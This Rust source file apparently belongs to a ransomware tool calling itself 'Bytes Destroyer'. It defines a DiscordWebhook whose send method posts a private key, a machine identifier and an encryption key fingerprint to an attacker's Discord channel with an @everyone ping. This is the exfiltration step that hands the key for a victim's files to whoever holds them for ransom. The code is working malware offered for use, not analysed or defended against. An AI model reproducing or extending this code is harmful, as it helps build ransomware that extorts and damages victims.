use reqwest::Client;
use serde_json::json;
use tokio::runtime::Handle;

pub struct DiscordWebhook {
    pub url: String,
    pub private_key: String,
    pub machine_identifier: String,
    pub encryption_key_fingerprint: String,
}

impl DiscordWebhook {
    pub fn new(
        url : String,
        private_key: String,
        machine_identifier: String,
        encryption_key_fingerprint: String,
    ) -> Result<DiscordWebhook, String> {
        Ok(DiscordWebhook {
            url,
            private_key,
            machine_identifier,
            encryption_key_fingerprint,
        })
    }

    pub fn send(&self) -> Result<(), String> {
        let url = self.url.clone();
        let encryption_key_fingerprint = self.encryption_key_fingerprint.clone();
        let machine_identifier = self.machine_identifier.clone();
        let private_key = self.private_key.clone();

        Handle::try_current()
            .map_err(|e| e.to_string())?
            .spawn(async move {
                let client = Client::new();
                let payload = json!({
                    "username": "Bytes Destroyer",
                    "avatar_url": "",
                    "content": "@everyone",
                    "allowed_mentions": {
                        "parse": ["everyone"]
                    },
                    "embeds": [{
                        "title": "Machine Information",
                        "color": 0x3D2022,
                        "fields": [
                            {
                                "name": "Private Key",
                                "value": private_key,
                                "inline": false
                            },
                            {
                                "name": "Machine Identifier",
                                "value": machine_identifier,
                                "inline": false
                            },
                            {
                                "name": "Encryption Key Fingerprint",
                                "value": encryption_key_fingerprint,
                                "inline": false
                            }
                        ]
                    }]
                });
                let _ = client.post(url).json(&payload).send().await;
            });

        Ok(())
    }
}
